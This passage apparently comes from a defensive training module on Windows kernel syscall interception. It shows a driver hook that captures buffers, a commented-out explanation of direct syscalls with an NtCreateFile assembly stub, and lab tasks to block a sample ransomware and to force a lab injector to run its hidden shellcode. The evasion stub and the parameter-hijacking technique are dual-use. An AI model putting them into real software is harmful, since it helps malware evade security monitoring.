	HANDLE FileHandle,
	HANDLE Event,
	PIO_APC_ROUTINE ApcRoutine,
	PVOID ApcContext,
	PIO_STATUS_BLOCK IoStatusBlock,
	PVOID Buffer,
	ULONG Length,
	PLARGE_INTEGER ByteOffset,
	PULONG Key
) {

	PVOID buffer = ExAllocatePool2(POOL_FLAG_NON_PAGED, Length, 'msg');   // Buffer's memory space is allocated

	if (buffer) {

		RtlCopyMemory(buffer, Buffer, Length);  // Buffer content is copied to the allocated memory space

		RAW_BUFFER rawBuf;

		rawBuf.buffer = (BYTE*)buffer;
		rawBuf.size = Length;
		rawBuf.pid = PsGetProcessId(PsGetCurrentProcess());
		RtlCopyMemory(rawBuf.procName, PsGetProcessImageFileName(PsGetCurrentProcess()), 15); // + Information about the process & buffer is retrieved

		if (!CallbackObjects::GetBytesQueue()->Enqueue(rawBuf)) { // Appending data to a queue to be later analyzed by the user-mode process that will dequeue the data 
			ExFreePool(rawBuf.buffer);
		}
	}
}
```

The particularity of BEOTM is that it applies the alternative system call handler to `all newly created processes` on the system, and disabling it for all these threads before driver's unloading is somewhat complex. Therefore, to simply stop BEOTM and the interception, simply reset both the development and test machines, then re-enable debug mode on the test machine.

![Questions section with targets listed and reset option. Life left: 166 minutes.](images/module-303-070.png)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Malware or file downloads by adversaries are categorized by the MITRE ATT&CK framework under techniques such as 
            <a href="https://attack.mitre.org/techniques/T1105/">Ingress Tool Transfer (T1105)</a>, which enables actors to transfer tools or payloads to compromised systems for later execution.
        </p>
    </div>
</div>

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Monitoring files using YARA signatures aligns with the MITRE D3FEND technique 
            <a href="https://d3fend.mitre.org/technique/d3f:FileContentInspection/">File Content Inspection (D3-FCI)</a>.
        </p>
    </div>
</div>

---

This method, as we've seen, is highly powerful and, when combined with behavioral or signature-based analysis capabilities, enables a very effective detection methodology in Windows 10 environments where this mechanism is available (from Windows 10 20H1 to 22H2). It also offers a powerfull alternative to traditional user-mode hooks, which have proven to be vulnerable over the years due to their presence in user space.


<!--

---

## Validating System Calls Integrity

This interception method can also be used to verify the integrity of system calls issued from user-mode. Some artifacts [manually implement system calls](https://www.ired.team/offensive-security/defense-evasion/using-syscalls-directly-from-visual-studio-to-bypass-avs-edrs) by replicating the same semantics as the syscall stubs in ntdll—specifically, by setting the appropriate value in the RAX register and executing the Syscall instruction—to bypass user-mode hooks placed in Ntdll.dll. In this way, the transition to kernel mode is initiated directly by the artifact itself, eliminating the need to go through Ntdll and avoiding potential interception by hooks. Here is an example of a manually defined system call for `NtCreateFile`:

```cpp
.code
	SysNtCreateFile proc
			mov r10, rcx
			mov eax, 55h
			syscall
			ret
	SysNtCreateFile endp
end
```

This technique is known as Manual Syscalls or [Direct Syscalls](https://www.paloaltonetworks.com/blog/security-operations/a-deep-dive-into-malicious-direct-syscall-detection/). An artifact that manually implements system calls is inherently attempting to evade potential hooks, which makes it `suspicious by design`.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            The use of direct system calls, often to bypass user-mode API hooks or EDR monitoring, aligns with the MITRE ATT&CK technique 
            <a href="https://attack.mitre.org/techniques/T1059/">Command and Scripting Interpreter (T1059)</a> when used in custom loaders, or more generally under 
            <a href="https://attack.mitre.org/techniques/T1055/">Process Injection (T1055)</a> and 
            <a href="https://attack.mitre.org/techniques/T1203/">Exploitation for Client Execution (T1203)</a>, depending on context.
        </p>
    </div>
</div>


We can easily think of a technique to detect fraudulent system calls, since our interception method is implemented in the kernel and captures all system calls, whether they go through `ntdll` or not. For each system call, we can capture the call stack and check whether the RIP value from the trap frame corresponds to an address within `ntdll.dll` by traversing the Process's VAD Tree. If it does, the system call passed through `ntdll.dll` before reaching the kernel. If not, it indicates an abnormal system call, which increases the level of suspicion or risk associated with the artifact:

![image](images/module-303-071.png)

-->


# Skills Assessment: Part 1

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **handsomware.exe**: `C:\Kernel-Telemetry-Test\Skill-Assessment\handsomware.exe`

---

You've been assigned by a company to develop a protection mechanism against ransomware attacks. Given that the kernel offers the most robust and privileged level of control, your mission is to build a kernel-mode driver that safeguards the `C:\To-Secure\` directory from any type of access attempt, regardless of the access source. This directory contains sensitive, encrypted data that must remain untouched.

The challenge `handsomware.exe` (`C:\Kernel-Telemetry-Test\Skill-Assessment\handsomware.exe`) is specifically designed to encrypt every file within `C:\To-secure\`:

![Ransomware message with skull art, ransom demand of 0.011 BTC, and list of encrypted files.](images/module-303-073.png)

Your objective is to intercept and prevent its actions before any harm can occur. Once the ransomware is successfully `denied access` to all files within the directory when it tries to open them, it will return the flag in the format `HTB{***}`.

![Access denied messages for multiple files in the "To-secure" directory.](images/module-303-072.png)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
		  <code>handsomware.exe</code> will attempt to encrypt files whose names begin with “<code>file</code>” under <code>C:\To-secure</code>. If you fail to stop <code>handsomware.exe</code> and it succeeds to encrypt the contents of <code>C:\To-secure</code>, delete that folder’s contents and replace them with the contents of <code>C:\To-secure-Backup</code>.  
		</p>
    </div>
</div>

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
You can append your modifications to the <code>FileSystemMinifilter</code> Visual Studio project to avoid creating a new project. If you create your own minifilter driver, be sure to use the same INF file structure as in <code>FileSystemMinifilter</code> <i>(By replacing all occurences of "FileSystemMinifilter" by your driver's name) </i>and to include the include the <code>FltMgr.lib</code> file in the Additional Dependencies. <i><code>(Project -> Properties -> Linker -> Additional Dependencies -> Add ";$(DDK_LIB_PATH)\fltMgr.lib")</code></i></p>
    </div>
</div>


# Skills Assessment: Part 2

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **NotUrRegularInjector.exe**: `C:\Kernel-Telemetry-Test\Skill-Assessment\NotUrRegularInjector.exe`

---

Previously, we saw how alternative system call handlers could be used to `inspect` and `analyze` system calls. However, they can also be leveraged to `manipulate` system call parameters. By modifying the parameters within the TrapFrame received by the handler, these changes will be taken into account by the kernel. 

As an advanced security solution developer, you are now responsible for automating the execution of shellcode to facilitate its analysis and comprehension of its behavior.

Two encrypted shellcodes are locally loaded into the memory of `NotUrRegularInjector.exe` (`C:\Kernel-Telemetry-Test\Skill-Assessment\NotUrRegularInjector.exe`). Both encrypted shellcodes are loaded into regions with Read/Write/Execute (RWX) protection, are encrypted with the same key, and have the same size (334 bytes). Both shellcodes are malicious. However, only the second shellcode is decrypted and executed at the process start; the first remains encrypted in memory and is not immediately invoked. It appears to be a second-stage shellcode and is waiting for a command-and-control server signal before it can be decrypted and executed.

The encryption key is `unknown` and `difficult to recover` due to the heavy obfuscation present in the executable. Moreover, the decryption function and the encryption algorithm used are also `unknown`.

However, you aim to `force the decryption of the first shellcode` to understand its behavior without knowing the decryption key. You only know that the two shellcodes seem to be encrypted with the same key. Furthermore, you want to automate this process for all artifacts similar to `NotUrRegularInjector.exe` using a dedicated defensive driver. To achieve this, you will rely on a driver that leverages `Alternative System Call Handlers` which not only allow intercepting system call arguments but also `modifying` them.

Here is pseudocode of what `NotUrRegularInjector.exe` does when it is launched:

```text
shellcode1[] = "\x12\x34\x56..." -> 1st encrypted shellcode, creates flag.txt at C:\Temp\flag.txt

shellcode2[] = "\xab\xcd\xef..." -> 2nd encrypted shellcode, spawns a calculator process

vm1 = VirtualAlloc(RWX)	-> Allocates virtual memory for the 1st encrypted shellcode

vm2 = VirtualAlloc(RWX) -> Allocates virtual memory for the 2nd encrypted shellcode

WriteProcessMemory(vm1, shellcode1) -> Writes the content of the 1st encrypted shellcode buffer onto the 1st RWX allocated region

WriteProcessMemory(vm2, shellcode2) -> Writes the content of the 2nd encrypted shellcode buffer onto the 2nd RWX allocated region

DecryptionFunction(secretKey, vm2) -> Decrypts the content of the 2nd shellcode

CreateThread(vm2) -> Creates a thread to trigger the execution of the 2nd shellcode
```

In order to force the decryption and execution of the `first shellcode`, you must `hijack` the function's system call parameters so that it is the first shellcode that gets written into the second memory region, replacing the second shellcode buffer. This way, it will be the second shellcode that gets decrypted and executed. When the first shellcode is decrypted and executed, it will create a file named `flag.txt` in `C:\Temp`, containing the flag that you must enter below.

The following diagram illustrates what is currently happening: 

![Flowchart showing shellcode encryption, memory allocation, decryption, execution, and spawning of calc.exe process.](images/module-303-075.png)

And here is what you are expected to achieve in order to trigger the execution of the first shellcode:

![Flowchart showing shellcode encryption, memory allocation, decryption, execution, and creation of flag.txt.](images/module-303-074.png)

However, there are some challenges you need to take into account: `NotUrRegularInjector.exe` makes other decoy calls to `WriteProcessMemory` for behavior obfuscation, but only two of these write operations actually target `RWX` memory regions. Also, a limitation of alternative system call handlers is that you cannot easily retrieve the return value of a system call because it hasn't yet been processed by the kernel at the time you intercept it. As a result, you can't directly capture the return value of `VirtualAlloc` to identify the addresses of the allocated RWX regions. But not to worry, you can rely on the `Virtual Address Descriptor Tree` to obtain that information!


As a reminder, a VPN (Virtual Page Number) is a portion of a 64-bit address. Since memory addresses of memory regions allocated with `VirtualAlloc` are aligned, you can easily reconstruct the full 64-bit address from a VPN as follows for the VPN `0x7ff9f6540`:

```shell
0: kd> dx (0x7ff9f6540 << 12),x
(0x7ff9f6540 << 12),x : 0x7ff9f6540000     <--- x64 Address
```

---

#### AltSyscall Driver Unloading

Here’s the 3 steps to follow when it comes to unloading a driver leveraging alternative system call handlers, in order to avoid a BSOD:

1. Make sure that all the processes concerned by the alternative system call handler (that have the `AltSyscall` bit set to 1) are no longer running. In this case, `NotUrRegularInjector.exe` should not be running.
2. Set the `PsAltSystemCallHandlers[1]` to `0x0` with the following WinDbg command:

```shell
0: kd> eq PsAltSystemCallHandlers+0x8 0x0
```

3. Unload the driver with `undeploy.ps1` (`C:\Kernel-Telemetry-Test\undeploy.ps1`)

<div class="alert alert-danger fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i>Make sure to reset the value of PsAltSystemCallHandlers[1] to 0x0 in WinDbg before deploying a new driver that sets up alternative system call handlers. As we’ve seen earlier, overwriting an already set value at PsAltSystemCallHandlers[1] will lead to a BSOD. Also, if a thread dispatches its system call to an empty/invalid address in PsAltSystemCallHandlers[1], this will also lead to a BSOD. 
</div>

---

#### /INTEGRITYCHECK

Also, if you're using the [extended version](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-pssetcreateprocessnotifyroutineex) of the process creation notification callback as shown in the `AltSyscalls` project, do not forget to enable `/INTEGRITYCHECK` within the project configurations (_Project Properties -> Linker -> Command line -> Add `/INTEGRITYCHECK`_).

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Use WinDbg only as a guide or for analysis during the various stages of your driver development process. However, the redirection of the shellcode write must be handled by the driver itself, in order to become more familiar with the mechanisms of system call interception and manipulation.</p>
    </div>
</div>


